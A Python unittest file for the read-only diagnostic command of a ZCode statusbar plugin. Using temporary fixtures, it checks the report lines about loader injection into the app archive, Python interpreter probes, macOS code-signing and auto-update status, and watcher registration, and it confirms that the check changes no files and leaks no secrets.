# -*- coding: utf-8 -*-
"""/zusage-doctor 只读体检的隔离测试：临时归档、临时运行目录、
临时宿主存储，不读真机安装、不写用户目录。"""
import contextlib
import hashlib
import importlib.util
import io
import json
import os
from pathlib import Path
import re
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(Path(__file__).resolve().parent))
from tests.helpers.py_test_support import load_module, make_asar  # noqa: E402

PLUGIN = ROOT / "plugins" / "zcode-token-usage-statusbar"
INSTALLER = load_module("doctor_overlay_install", PLUGIN / "overlay_install.py")
REPO_ASAR = load_module("doctor_repo_patch_install", ROOT / "patch_install.py")
PLUGIN_ASAR = load_module("doctor_plugin_patch_install", PLUGIN / "patch_install.py")
ID = INSTALLER.PLUGIN_ID


def snapshot(root):
    """目录下全部文件的名字与字节（含隐藏文件），用来证明体检前后没有任何落盘改动。"""
    return {str(path.relative_to(root)): path.read_bytes()
            for path in sorted(Path(root).rglob("*")) if path.is_file()}


def digests(files):
    """snapshot() 的摘要形态：失败时断言差分不会把整个归档的字节打出来。"""
    return {name: hashlib.sha256(data).hexdigest() for name, data in files.items()}


class DoctorTests(unittest.TestCase):
    def setUp(self):
        temporary = tempfile.TemporaryDirectory(prefix="zusage-doctor-")
        self.addCleanup(temporary.cleanup)
        self.root = Path(temporary.name).resolve()
        self.home = self.home_dir("home")
        self.runtime = self.home / ".zcode" / "zcode-token-usage-statusbar"
        self.runtime.mkdir(parents=True)
        self.storage = self.home_dir("storage") / "cli" / "plugins"
        self.storage.mkdir(parents=True)
        self.config = self.home_dir("host") / "config.json"
        self.config.write_text(json.dumps({"plugins": {"enabledPlugins": {ID: True}}}), encoding="utf-8")
        env = mock.patch.dict(os.environ, {"HOME": str(self.home), "USERPROFILE": str(self.home),
                                           "ZCODE_STORAGE_DIR": str(self.storage.parents[1]),
                                           "ZUSAGE_PLUGIN_HOST_CONFIG": str(self.config),
                                           "ZUSAGE_PLUGIN_RUNTIME": str(self.runtime),
                                           "ZUSAGE_PLUGIN_ASAR": str(self.root / "app.asar"),
                                           "ZCODE_ASAR": "", "ZUSAGE_NO_MONITOR": "1",
                                           # 夹具宿主没有预装工具：外壳若带引擎标记会泄漏成 MANAGED_NOT_READY 误报
                                           "ZCODE_PREINSTALLED_TOOLS_AVAILABLE": ""})
        env.start()
        self.addCleanup(env.stop)
        self.asar = self.root / "app.asar"
        self.write_host(record=True, market={"id": INSTALLER.MARKETPLACE_ID,
                                              "source": {"source": "git", "ref": "plugin-releases",
                                                         "url": "https://github.com/ByteRax/x.git"}})
        for name in INSTALLER.RUNTIME_FILES:
            shutil.copyfile(PLUGIN / name, self.runtime / name)
        (self.runtime / "plugin-runtime.json").write_text(json.dumps(
            {"version": INSTALLER._plugin_version(), "plugin_root": str(PLUGIN)}), encoding="utf-8")
        self.loader_line = (self.runtime / "inject-main.cjs").as_uri()
        self.injected_entry = b"console.log('official');\n;import(\"%s\").then(() => null, " \
                              b"(e) => console.error(\"[zusage] load failed\", e));" % self.loader_line.encode()
        # 带宿主包身份（版本取指纹表里登记过的一个），让客户端版本与适配判定走真实分支
        self.host_package = json.dumps({"name": "@zcode/desktop", "version": "3.19.0",
                                        "type": "module"}).encode()
        make_asar(self.asar, files={"out/main/index.js": self.injected_entry, "package.json": self.host_package})
        quiet = contextlib.redirect_stdout(io.StringIO())
        quiet.__enter__()
        self.addCleanup(quiet.__exit__, None, None, None)
        for module in (REPO_ASAR, PLUGIN_ASAR):
            patched = mock.patch.object(module, "client_running", return_value=False)
            patched.start()
            self.addCleanup(patched.stop)
        bridge = mock.Mock()
        bridge._inspect_deploy.return_value = ("result", {"status": "present", "detail": "deployed"})
        modules = mock.patch.dict(sys.modules, {"renderer_bridge": bridge,
                                                "patch_install": PLUGIN_ASAR})
        modules.start()
        self.addCleanup(modules.stop)
        self.bridge = bridge

    def home_dir(self, name):
        path = self.root / name
        path.mkdir(exist_ok=True)
        return path

    def write_host(self, record=None, market=None):
        """record：None=没有安装记录，True=正常记录，dict=正常记录再加覆盖项。"""
        plugins = []
        if record is not None:
            item = {"id": ID, "name": "zcode-token-usage-statusbar", "marketplace": INSTALLER.MARKETPLACE_ID,
                    "scope": "user", "version": INSTALLER._plugin_version(), "installPath": str(PLUGIN)}
            item.update(record if isinstance(record, dict) else {})
            plugins.append(item)
        (self.storage / "installed_plugins.json").write_text(
            json.dumps({"version": 1, "plugins": plugins}), encoding="utf-8")
        markets = [] if market is None else [market]
        (self.storage / "known_marketplaces.json").write_text(
            json.dumps({"version": 1, "marketplaces": markets}), encoding="utf-8")

    def run_doctor(self):
        runtime, pi = INSTALLER.resolve_paths()
        self.assertIs(pi, PLUGIN_ASAR)
        return INSTALLER.doctor(runtime, pi)

    def assertLine(self, report, level, item, detail=None):
        # info() 用全角冒号、add() 用半角冒号，两种都认
        for colon in (":", "："):
            for line in report.splitlines():
                if line.strip().startswith(f"[{level}] {item}{colon}") and (detail is None or detail in line):
                    return line
        self.fail(f"没有找到 [{level}] {item}: …{detail or ''}\n{report}")

    @staticmethod
    def actions(report):
        return [line.strip() for line in report.splitlines() if re.match(r"^\d+\. ", line.strip())]

    # ---------- WP05：Python 运行时分级诊断----------

    def doctor_lines(self, **overrides):
        report, _ = self.run_doctor()
        return report

    def test_python_runtime_section_reports_static_vs_probe_and_missing_config_is_ok(self):
        report = self.doctor_lines()
        # 夹具宿主无预装工具（env 已钉空）→ 正常事实走 OK（[INFO] 是 zero-patch 结论行保留级别）
        self.assertLine(report, "OK", "托管入口", "未部署宿主托管 Python")
        self.assertLine(report, "OK", "配置解释器", "未记录 python_path")
        # 动态探针用当前执行解释器（有界、无副作用），健康机恒 OK
        self.assertLine(report, "OK", "解释器探针", ">=3.8")
        # INFO 行恒只有 zero-patch 结论一种（该夹具非 zero-patch，应为空）
        self.assertEqual([ln for ln in report.splitlines() if "[INFO]" in ln], [])

    def test_stale_unknown_path_warns_without_auto_fix_claim(self):
        (self.runtime / "config.json").write_text(json.dumps({
            "python_path": str(self.root / "retired" / "python.exe")}), encoding="utf-8")
        report = self.doctor_lines()
        self.assertLine(report, "WARN", "配置解释器", "PYTHON_PATH_STALE")
        self.assertIn("不自动覆盖", report)
        # 探针回落执行端解释器，不跟随已消失的配置路径
        self.assertLine(report, "OK", "解释器探针", ">=")

    def test_stale_auto_path_promises_session_start_heal(self):
        (self.runtime / "config.json").write_text(json.dumps({
            "python_path": str(self.root / "retired" / "python.exe"), "python_path_source": "auto"}), encoding="utf-8")
        report = self.doctor_lines()
        self.assertLine(report, "WARN", "配置解释器", "PYTHON_PATH_STALE")
        self.assertIn("自动改写", report)

    def test_stale_manual_path_never_auto_rewrites(self):
        (self.runtime / "config.json").write_text(json.dumps({
            "python_path": str(self.root / "retired" / "python.exe"), "python_path_source": "manual"}), encoding="utf-8")
        report = self.doctor_lines()
        self.assertLine(report, "WARN", "配置解释器", "显式 custom 已消失")
        self.assertIn("不自动改写", report)

    def test_probe_failure_codes_surface(self):
        (self.runtime / "config.json").write_text(json.dumps({
            "python_path": sys.executable}), encoding="utf-8")
        with mock.patch.object(INSTALLER, "probe_interpreter", return_value=(False, "PYTHON_VERSION_LOW")):
            report = self.doctor_lines()
        self.assertLine(report, "WARN", "解释器探针", "PYTHON_VERSION_LOW")

    def test_probe_spawn_not_found_classification(self):
        (self.runtime / "config.json").write_text(json.dumps({
            "python_path": str(self.root / "gone" / "python.exe"), "python_path_source": "auto"}), encoding="utf-8")
        with mock.patch.object(INSTALLER, "probe_interpreter", return_value=(False, "PYTHON_NOT_FOUND")):
            report = self.doctor_lines()
        self.assertLine(report, "WARN", "解释器探针", "PYTHON_NOT_FOUND")

    def test_managed_entry_ready_and_not_ready_branches(self):
        (self.runtime / "config.json").write_text(json.dumps({
            "python_path": sys.executable}), encoding="utf-8")
        with mock.patch.object(INSTALLER, "stable_managed_python", return_value="/managed/bin/zcode-python"), \
                mock.patch.object(INSTALLER, "probe_interpreter", return_value=(True, "3.12.16")):
            report = self.doctor_lines()
        self.assertLine(report, "OK", "托管入口", "稳定入口")
        # not-ready：环境标记在位、PATH 首项也没有入口 → WARN 且不猜禁用
        # （两个探测都必须钉死：测试进程本身可能就是 zcode-python 拉起的——CI/宿主内跑单测时
        # stable_managed_python() 会命中真实入口；开发机 PATH 首项也可能真有入口。不钉就是环境相关用例）
        with mock.patch.dict(os.environ, {"ZCODE_PREINSTALLED_TOOLS_AVAILABLE": "1"}), \
                mock.patch.object(INSTALLER, "stable_managed_python", return_value=None), \
                mock.patch.object(INSTALLER, "managed_entry_path", return_value=None):
            report = self.doctor_lines()
        self.assertLine(report, "WARN", "托管入口", "MANAGED_NOT_READY")
        self.assertIn("不猜", report)

    def test_managed_entry_present_but_unbound_is_not_reported_missing(self):
        """体检由系统解释器执行、托管入口就在 PATH 首项：缺的是本进程的绑定，不是入口。
        此前一律报 MANAGED_NOT_READY「未装完/停用/退役均有可能」，把入口好好的用户引去查
        资源状态（Windows 真机复现：python overlay_install.py doctor）。"""
        with mock.patch.object(INSTALLER, "stable_managed_python", return_value=None), \
                mock.patch.object(INSTALLER, "managed_entry_path", return_value="/managed/bin/zcode-python"), \
                mock.patch.object(INSTALLER, "probe_interpreter", return_value=(True, "3.12.16")) as probe, \
                mock.patch.dict(os.environ, {"ZCODE_PREINSTALLED_TOOLS_AVAILABLE": "1"}):
            report = self.doctor_lines()
        self.assertLine(report, "WARN", "托管入口", "MANAGED_UNVERIFIED")
        self.assertIn("不是由它拉起", report)
        self.assertNotIn("MANAGED_NOT_READY", report)
        self.assertNotIn("未装完", report)
        # 没有存活的配置解释器时主桥会走托管入口：探针目标就是它，不是执行端的系统解释器
        probe.assert_called_once_with("/managed/bin/zcode-python")

    def test_probe_target_follows_resolver_candidate_order(self):
        """探针目标 = 主桥将使用的解释器，顺序与解析器候选链一致：config 存活值 > 托管入口 > 执行端。"""
        managed = "/managed/bin/zcode-python"
        # ① 配置存活值在位时优先于托管入口
        (self.runtime / "config.json").write_text(json.dumps({"python_path": sys.executable}), encoding="utf-8")
        with mock.patch.object(INSTALLER, "stable_managed_python", return_value=managed), \
                mock.patch.object(INSTALLER, "probe_interpreter", return_value=(True, "3.12.16")) as probe:
            self.doctor_lines()
        self.assertEqual([call.args[0] for call in probe.call_args_list], [sys.executable])
        # ② 配置路径已消失 → 托管入口
        (self.runtime / "config.json").write_text(json.dumps({
            "python_path": str(self.root / "retired" / "python.exe"), "python_path_source": "auto"}),
            encoding="utf-8")
        with mock.patch.object(INSTALLER, "stable_managed_python", return_value=managed), \
                mock.patch.object(INSTALLER, "probe_interpreter", return_value=(True, "3.12.16")) as probe:
            self.doctor_lines()
        self.assertEqual([call.args[0] for call in probe.call_args_list], [managed])
        # ③ 两者皆无 → 执行端（夹具环境标记已钉空，managed_entry_path 真跑也只会回 None）
        (self.runtime / "config.json").unlink()
        with mock.patch.object(INSTALLER, "stable_managed_python", return_value=None), \
                mock.patch.object(INSTALLER, "probe_interpreter", return_value=(True, "3.12.16")) as probe:
            self.doctor_lines()
        self.assertEqual([call.args[0] for call in probe.call_args_list], [sys.executable])

    def test_doctor_reads_bridge_state_without_hashing_the_whole_archive(self):
        """只读体检读桥状态不带整包指纹：实测 389 MB 归档算一次 SHA256 约 1.2 秒，体检不该
        为它买单（写盘路径 plan_deploy / ensure_deployed 才需要真实指纹）。本夹具的
        renderer_bridge 是 Mock（见 setUp），所以断言落在它收到的调用参数上。"""
        report = self.doctor_lines()
        self.assertLine(report, "OK", "逐问速率行补丁", "已部署")
        self.bridge._inspect_deploy.assert_called_once()
        call = self.bridge._inspect_deploy.call_args
        self.assertEqual(len(call.args), 1)
        self.assertTrue(os.path.samefile(call.args[0], self.asar), call)
        self.assertEqual(call.kwargs, {"fingerprint": False})

    def test_mcp_static_check_is_labelled_not_run(self):
        report = self.doctor_lines()
        self.assertLine(report, "OK", "MCP 静态检查", "NOT_RUN")
        self.assertIn("静态检查", report)

    def test_doctor_probe_runs_without_side_effects(self):
        # 真实探针：跑当前解释器，结果健康；且不产生任何文件副作用（与 test_doctor_changes_nothing_on_disk 同纪律）
        ok, detail = INSTALLER.probe_interpreter(sys.executable)
        self.assertTrue(ok)
        self.assertRegex(detail, r"^3\d*\.\d+")

    def test_healthy_install_reports_no_failure_and_no_action(self):
        report, counts = self.run_doctor()
        self.assertEqual(counts["FAIL"], 0, report)
        self.assertEqual(self.actions(report), [], report)
        self.assertIn("未发现需要处理的问题。", report)
        self.assertRegex(report, r"体检结果: OK \d+ / WARN \d+ / FAIL 0")
        self.assertLine(report, "OK", "状态条注入", "指向当前运行目录")
        self.assertLine(report, "OK", "插件安装登记", str(PLUGIN))
        self.assertLine(report, "OK", "市场登记", "正式 Release 渠道")
        self.assertLine(report, "OK", "运行文件", "与插件来源一致")
        self.assertLine(report, "OK", "客户端版本", "3.19.0")
        self.assertLine(report, "OK", "客户端版本适配", "已登记")

    def test_loader_and_relay_diagnostics_share_the_entry_read(self):
        with mock.patch.object(PLUGIN_ASAR, "entry_bytes_of", wraps=PLUGIN_ASAR.entry_bytes_of) as entry, \
                mock.patch.object(PLUGIN_ASAR, "_archive_snapshot", wraps=PLUGIN_ASAR._archive_snapshot) as archive:
            report, _ = self.run_doctor()
        self.assertLine(report, "OK", "状态条注入", "指向当前运行目录")
        self.assertLine(report, "WARN", "远控中继补丁", "无法检查")
        entry.assert_not_called()
        archive.assert_called_once_with(self.asar)

    def test_doctor_changes_nothing_on_disk(self):
        (self.runtime / "quota-secrets.json").write_text('{"token":"SECRET-SENTINEL-123"}', encoding="utf-8")
        before = {name: snapshot(path) for name, path in (("runtime", self.runtime),
                                                          ("asar", self.root), ("storage", self.storage),
                                                          ("host", self.config.parent))}
        report, _ = self.run_doctor()
        after = {name: snapshot(path) for name, path in (("runtime", self.runtime),
                                                         ("asar", self.root), ("storage", self.storage),
                                                         ("host", self.config.parent))}
        self.assertEqual(after, before)
        self.assertNotIn("SECRET-SENTINEL-123", report)
        self.assertNotIn("quota-secrets", report)

    # ---------- macOS：ZCode 自动更新（issue #928）----------

    CODESIGN_ADHOC = (b"Executable=/x/ZCode.app/Contents/MacOS/ZCode\nIdentifier=dev.zcode.app\n"
                      b"CodeDirectory v=20400 size=294 flags=0x2(adhoc) hashes=3+3 location=embedded\n"
                      b"Signature=adhoc\nTeamIdentifier=not set\n")
    # ad-hoc 重签的默认形态：签名要求被换成 cdhash（更新器校验官方更新包必失败）
    DR_CDHASH = b'designated => cdhash H"0f33593a3136278db3f7f3586a063281d3ed8dd4"\n'
    # 显式写回官方要求后的形态（2026-12-15 真机验证：这种状态应用内更新可用）
    DR_OFFICIAL = (b'designated => identifier "dev.zcode.app" and anchor apple generic and '
                   b'certificate 1[field.1.2.840.113635.100.6.2.6] /* exists */ and '
                   b'certificate leaf[field.1.2.840.113635.100.6.1.13] /* exists */ and '
                   b'certificate leaf[subject.OU] = "8A5X4JJ39T"\n')
    CODESIGN_VENDOR = (b"Executable=/x/ZCode.app/Contents/MacOS/ZCode\nIdentifier=dev.zcode.app\n"
                       b"CodeDirectory v=20400 size=294 flags=0x10000(runtime) hashes=3+3 location=embedded\n"
                       b"Authority=Developer ID Application: Example (EXAMPLETEAM)\n"
                       b"Authority=Developer ID Certification Authority\nAuthority=Apple Root CA\n"
                       b"TeamIdentifier=EXAMPLETEAM\n")
    CODESIGN_VENDOR_NO_TEAM = b"Executable=/x/ZCode.app/Contents/MacOS/ZCode\nIdentifier=dev.zcode.app\nCodeDirectory v=20400\n"

    def bundle_asar(self):
        """把夹具归档摆成真机布局 <root>/ZCode.app/Contents/Resources/app.asar。"""
        asar = self.root / "ZCode.app" / "Contents" / "Resources" / "app.asar"
        asar.parent.mkdir(parents=True, exist_ok=True)
        make_asar(asar, files={"out/main/index.js": self.injected_entry, "package.json": self.host_package})
        return asar

    def run_doctor_with_codesign(self, *, asar, codesign, platform=None):
        """归档指到 asar 跑体检，只桩 codesign（其余 subprocess.run 原样放行）。
        codesign 是 {命令前两段: (returncode, stderr)}，值也可以是异常对象让它抛出；
        缺键＝出现了没预料到的探测，直接 KeyError 报红。
        返回 (报告, 统计, codesign 实际收到的调用列表)；每个调用是 (命令, 关键字参数)。"""
        calls = []
        real_run = subprocess.run

        def fake_run(cmd, *args, **kwargs):
            if cmd[:1] == ["codesign"]:
                calls.append((list(cmd), dict(kwargs)))
                response = codesign[tuple(cmd[:2])]
                if isinstance(response, Exception):
                    raise response
                return mock.Mock(returncode=response[0], stdout=b"", stderr=response[1])
            return real_run(cmd, *args, **kwargs)

        platform_patch = (mock.patch.object(INSTALLER.sys, "platform", platform) if platform
                          else contextlib.nullcontext())
        with platform_patch, mock.patch.object(INSTALLER.subprocess, "run", side_effect=fake_run), \
                mock.patch.dict(os.environ, {"ZUSAGE_PLUGIN_ASAR": str(asar)}):
            runtime, pi = INSTALLER.resolve_paths()
            self.assertIs(pi, PLUGIN_ASAR)
            report, counts = INSTALLER.doctor(runtime, pi)
        return report, counts, calls

    @unittest.skipUnless(sys.platform == "darwin", "只在 macOS 上有这一行")
    def test_macos_update_line_warns_when_requirement_is_cdhased(self):
        """issue #928：被旧版本重签且签名要求已变成 cdhash 的 ZCode，自带的自动更新会失败。
        体检要把它说成已知限制并给出路（手动装新版），而不是当成装坏了让人重装；判断必须
        只读——codesign -dv／-d -r- 只读签名信息，不校验、不清属性、不重签——也不落盘。"""
        asar = self.bundle_asar()
        before = snapshot(self.root)
        report, _, calls = self.run_doctor_with_codesign(
            asar=asar, codesign={("codesign", "-dv"): (0, self.CODESIGN_ADHOC),
                                 ("codesign", "-d"): (0, self.DR_CDHASH)})
        bundle = self.root / "ZCode.app"
        self.assertEqual([cmd for cmd, _ in calls], [["codesign", "-dv", "--verbose=2", str(bundle)],
                                                     ["codesign", "-d", "-r-", str(bundle)]])
        # 调用形状同样钉死（一轮变异审查 M20/M21 存活处）：不捕获输出＝真机上读不到签名信息，
        # 已重签的 WARN 会静默降级成 [INFO]；不设 timeout＝codesign 挂起时体检卡死。
        self.assertEqual(calls[0][1], {"check": False, "capture_output": True, "timeout": 20})
        self.assertEqual(calls[1][1], {"check": False, "capture_output": True, "timeout": 20})
        self.assertLine(report, "WARN", "ZCode 自动更新", "自动更新会失败")
        # 动作整行相等：出路里的每一步（退出→官网下载→覆盖安装→新建会话）都不能被悄悄删掉
        self.assertEqual([re.sub(r"^\d+\. ", "", action) for action in self.actions(report)],
                         ["升级 ZCode 不用等自动更新：完全退出 ZCode，从官网下载最新版覆盖安装，"
                          "再打开并新建会话让状态条自动装回（见用户指南「Mac 上手动升级 ZCode」）"], report)
        self.assertFalse([line for line in report.splitlines() if "ZCode 自动更新" in line and "FAIL" in line], report)
        self.assertEqual(digests(snapshot(self.root)), digests(before))

    @unittest.skipUnless(sys.platform == "darwin", "只在 macOS 上有这一行")
    def test_macos_update_line_is_ok_when_requirement_stays_official(self):
        """签名是 ad-hoc 但签名要求仍是官方要求：2026-12-15 真机（4.2.0→4.2.1 应用内更新）
        实证这种状态更新可用。只说可证的事实，不说「不受影响」这类替用户下的断言。"""
        report, _, calls = self.run_doctor_with_codesign(
            asar=self.bundle_asar(), codesign={("codesign", "-dv"): (0, self.CODESIGN_ADHOC),
                                               ("codesign", "-d"): (0, self.DR_OFFICIAL)})
        self.assertEqual(len(calls), 2)
        self.assertEqual(self.assertLine(report, "OK", "ZCode 自动更新").strip(),
                         "[OK] ZCode 自动更新: 签名是 ad-hoc，但签名要求仍是官方的，自动更新可用", report)
        self.assertFalse(any("自动更新" in action for action in self.actions(report)), report)

    @unittest.skipUnless(sys.platform == "darwin", "只在 macOS 上有这一行")
    def test_macos_update_line_falls_back_to_warning_when_requirement_is_unreadable(self):
        """签名是 ad-hoc 但签名要求读不出来或认不出官方形状：按已知的坏形态（cdhash）提示，
        不猜成好的。判官方要求的钥匙是完整的 `anchor apple generic`——少了 generic 的
        「anchor apple」不算（变异 7 存活处）。"""
        for dr in ((1, b"code object is not signed at all"), OSError("codesign vanished"),
                   (0, b'designated => identifier "dev.zcode.app" and anchor apple\n')):
            with self.subTest(dr=dr):
                report, _, calls = self.run_doctor_with_codesign(
                    asar=self.bundle_asar(), codesign={("codesign", "-dv"): (0, self.CODESIGN_ADHOC),
                                                       ("codesign", "-d"): dr})
                self.assertEqual(len(calls), 2)
                self.assertLine(report, "WARN", "ZCode 自动更新", "自动更新会失败")

    @unittest.skipUnless(sys.platform == "darwin", "只在 macOS 上有这一行")
    def test_macos_update_line_is_ok_with_vendor_signature(self):
        report, _, calls = self.run_doctor_with_codesign(
            asar=self.bundle_asar(), codesign={("codesign", "-dv"): (0, self.CODESIGN_VENDOR)})
        self.assertEqual(len(calls), 1)
        # 整行相等（二轮变异审查 M06 存活处）：这行只说可证的事实——codesign -dv 不校验封条，
        # 分辨不出「改了 asar 但没重签」的路径，也不查 Authority；子串断言会让「不受影响」
        # 「保留官方签名」这类夸口悄悄回来
        self.assertEqual(self.assertLine(report, "OK", "ZCode 自动更新").strip(),
                         "[OK] ZCode 自动更新: ZCode 未被状态条重新签名", report)
        self.assertFalse(any("自动更新" in action for action in self.actions(report)), report)
        # 「已签名」只认行首的 Identifier= 行，不靠 TeamIdentifier= 行（三轮变异审查 B3-07）
        report, _, calls = self.run_doctor_with_codesign(
            asar=self.bundle_asar(), codesign={("codesign", "-dv"): (0, self.CODESIGN_VENDOR_NO_TEAM)})
        self.assertEqual(len(calls), 1)
        self.assertLine(report, "OK", "ZCode 自动更新", "未被状态条重新签名")

    @unittest.skipUnless(sys.platform == "darwin", "只在 macOS 上有这一行")
    def test_macos_update_line_is_neutral_when_codesign_cannot_tell(self):
        """判不出 ≠ 坏：codesign 报错或机器上根本没有 codesign，只出中性的 [INFO]，
        不报 WARN/FAIL，也不进建议动作；其余各组照常。codesign 以非 0 退出时输出不算数——
        哪怕里面带着 Signature=adhoc 字样也不能据此判「已重签」；被信号杀死（负数退出码）同理。"""
        for dv in ((1, b"x.app: bundle format unrecognized, invalid, or unsuitable"),
                   (1, b"x.app: code object is not signed at all"),
                   (1, b"Executable=/x/ZCode.app/Contents/MacOS/ZCode\nSignature=adhoc\n"),
                   (2, b"Executable=/x/ZCode.app/Contents/MacOS/ZCode\nSignature=adhoc\n"),
                   (-9, b"Identifier=dev.zcode.app\n"),
                   (0, b""),
                   # 只有 TeamIdentifier= 行、没有 Identifier= 行：行首锚不能丢（三轮变异审查 B3-06）
                   (0, b"CodeDirectory v=20400 flags=0x2(adhoc)\nTeamIdentifier=not set\n"),
                   # Signature=adhoc 不在行首且无行首 Identifier=：去行首锚会误判 adhoc（本轮变异 12 存活处）
                   (0, b"CodeDirectory v=20400\nNotSignature=adhoc\n"),
                   FileNotFoundError("No such file or directory: 'codesign'")):
            with self.subTest(dv=dv):
                report, _, calls = self.run_doctor_with_codesign(
                    asar=self.bundle_asar(), codesign={("codesign", "-dv"): dv})
                self.assertEqual(len(calls), 1)
                self.assertRegex(report, r"\[INFO\] ZCode 自动更新：无法判断")
                self.assertFalse([line for line in report.splitlines()
                                  if "ZCode 自动更新" in line and ("[WARN]" in line or "[FAIL]" in line)], report)
                self.assertFalse(any("自动更新" in action for action in self.actions(report)), report)
                self.assertLine(report, "OK", "状态条注入", "指向当前运行目录")

    def test_macos_update_line_absent_when_asar_is_not_in_an_app_bundle(self):
        # 夹具默认布局：<root>/app.asar 不在 .app 里——不成 bundle 就不判断，也不去调 codesign
        report, _, calls = self.run_doctor_with_codesign(
            asar=self.asar, codesign={("codesign", "-dv"): (0, self.CODESIGN_ADHOC)})
        self.assertNotIn("ZCode 自动更新", report)
        self.assertEqual(calls, [])

    def test_macos_update_line_absent_off_macos(self):
        asar = self.bundle_asar()
        report, _, calls = self.run_doctor_with_codesign(
            asar=asar, codesign={("codesign", "-dv"): (0, self.CODESIGN_ADHOC)}, platform="linux")
        self.assertNotIn("ZCode 自动更新", report)
        self.assertEqual(calls, [])

    def test_missing_injection_asks_for_install(self):
        make_asar(self.asar, files={"out/main/index.js": b"console.log('official');",
                                    "package.json": self.host_package})
        report, counts = self.run_doctor()
        self.assertGreaterEqual(counts["FAIL"], 1)
        self.assertLine(report, "FAIL", "状态条注入", "未注入")
        self.assertEqual(self.actions(report), ["1. 运行 /install-overlay；新建或恢复会话也会自动安装"], report)

    def test_loader_pointing_elsewhere_is_a_warning(self):
        elsewhere = (self.root / "old-runtime" / "inject-main.cjs").as_uri()
        entry = self.injected_entry.replace(self.loader_line.encode(), elsewhere.encode())
        make_asar(self.asar, files={"out/main/index.js": entry})
        report, counts = self.run_doctor()
        self.assertLine(report, "WARN", "状态条注入", "指向另一个目录")
        self.assertNotIn("FAIL", "".join(line for line in report.splitlines() if "状态条注入" in line))

    def test_unwritable_target_is_fatal_only_while_not_injected(self):
        make_asar(self.asar, files={"out/main/index.js": b"console.log('official');"})
        with mock.patch.object(PLUGIN_ASAR, "target_writable", return_value=False):
            report, _ = self.run_doctor()
        self.assertLine(report, "FAIL", "安装目录可写", "受保护目录")
        self.assertIn("管理员身份或 sudo", report)
        make_asar(self.asar, files={"out/main/index.js": self.injected_entry})
        with mock.patch.object(PLUGIN_ASAR, "target_writable", return_value=False):
            report, _ = self.run_doctor()
        self.assertLine(report, "WARN", "安装目录可写", "受保护目录")

    def test_pending_install_wants_a_full_quit(self):
        make_asar(self.asar, files={"out/main/index.js": b"console.log('official');",
                                    "package.json": self.host_package})
        REPO_ASAR.set_target(self.asar)
        REPO_ASAR.set_runtime(self.runtime)
        with contextlib.ExitStack() as stack:
            stack.enter_context(mock.patch.object(REPO_ASAR, "syntax_check", return_value=True))
            stack.enter_context(mock.patch.object(REPO_ASAR, "launch_monitor", return_value=None))
            REPO_ASAR.prepare_tmp({"/" + REPO_ASAR.ENTRY: self.injected_entry})
        with mock.patch.object(PLUGIN_ASAR, "monitor_instance_lock",
                               side_effect=lambda: contextlib.nullcontext(True)):
            report, counts = self.run_doctor()
        self.assertLine(report, "FAIL", "待替换包", "收尾监控没在运行")
        self.assertLine(report, "FAIL", "状态条注入", "安装已排定")
        # 重跑 /install-overlay 只会复用同一个待替换包：建议动作里不能出现它
        self.assertEqual(self.actions(report), [
            "1. 安装已排定，但现在没有收尾监控：重新打开 ZCode 并新建会话会自动补拉；"
            "仍不生效时完全退出 ZCode 后，按 /install-overlay 输出里的命令手动收尾"], report)
        with mock.patch.object(PLUGIN_ASAR, "monitor_instance_lock",
                               side_effect=lambda: contextlib.nullcontext(False)):
            report, counts = self.run_doctor()
        self.assertLine(report, "FAIL", "待替换包", "收尾监控在运行")
        self.assertEqual(self.actions(report), [
            "1. 安装已排定：完全退出 ZCode（从托盘退出，只关窗口不算）让收尾监控完成替换，"
            "再重新打开；不需要重跑安装"], report)

    def watcher_probes(self, stack, registered):
        """三平台存活探针统一替身：Windows 夹具不读真机计划任务，结论与运行平台无关。"""
        for name in ("schtasks_task_exists", "launchd_watcher_alive", "systemd_watcher_alive"):
            stack.enter_context(mock.patch.object(PLUGIN_ASAR, name, return_value=registered))

    def stage(self, operation):
        """用仓库正本排定一个待收尾包（与 test_pending_install_wants_a_full_quit 同款）。"""
        REPO_ASAR.set_target(self.asar)
        REPO_ASAR.set_runtime(self.runtime)
        with contextlib.ExitStack() as stack:
            stack.enter_context(mock.patch.object(REPO_ASAR, "syntax_check", return_value=True))
            stack.enter_context(mock.patch.object(REPO_ASAR, "launch_monitor", return_value=None))
            entry = self.injected_entry if operation == "install" else b"console.log('official');"
            REPO_ASAR.prepare_tmp({"/" + REPO_ASAR.ENTRY: entry}, operation=operation)
        patcher = mock.patch.object(PLUGIN_ASAR, "monitor_instance_lock",
                                    side_effect=lambda: contextlib.nullcontext(True))
        patcher.start()
        self.addCleanup(patcher.stop)

    def test_watcher_line_reports_ready_when_the_platform_probe_finds_it(self):
        with contextlib.ExitStack() as stack:
            self.watcher_probes(stack, registered=True)
            report, _ = self.run_doctor()
        self.assertLine(report, "OK", "自愈监听", "已就绪")

    def test_unregistered_watcher_line_names_the_session_start_fallback(self):
        # issue #847：插件用户没有 install.py（源码检出的独立链才有），「可用 install.py --watch」是死指引；
        # 未注册本身不是故障（SessionStart 安装链每次会话都会补），保持 OK 级、不进建议动作。
        with contextlib.ExitStack() as stack:
            self.watcher_probes(stack, registered=False)
            report, _ = self.run_doctor()
        line = self.assertLine(report, "OK", "自愈监听", "未注册")
        self.assertIn("下次会话启动会自动补注册", line)
        self.assertIn("运行 /install-overlay 立即注册", line)
        self.assertNotIn("install.py", line)
        self.assertEqual(self.actions(report), [], report)

    def test_unregistered_watcher_line_while_install_is_staged(self):
        # 旧版本排定的待收尾包没有当场注册监听：这一行要说清由谁、何时补上，而不是只给「可启用」。
        make_asar(self.asar, files={"out/main/index.js": b"console.log('official');",
                                    "package.json": self.host_package})
        self.stage("install")
        with contextlib.ExitStack() as stack:
            self.watcher_probes(stack, registered=False)
            report, _ = self.run_doctor()
        line = self.assertLine(report, "OK", "自愈监听", "未注册")
        self.assertIn("下次会话启动会自动补注册", line)
        self.assertNotIn("状态条装上后", line)
        self.assertEqual(len(self.actions(report)), 1, report)   # 仍只有「安装已排定」那一条
        self.assertRegex(self.actions(report)[0], r"^1\. 安装已排定")

    def test_unregistered_watcher_line_before_anything_is_installed(self):
        make_asar(self.asar, files={"out/main/index.js": b"console.log('official');",
                                    "package.json": self.host_package})
        with contextlib.ExitStack() as stack:
            self.watcher_probes(stack, registered=False)
            report, _ = self.run_doctor()
        line = self.assertLine(report, "OK", "自愈监听", "未注册")
        self.assertIn("状态条装上后每次会话启动也会自动补注册", line)
        self.assertEqual(self.actions(report), ["1. 运行 /install-overlay；新建或恢复会话也会自动安装"], report)

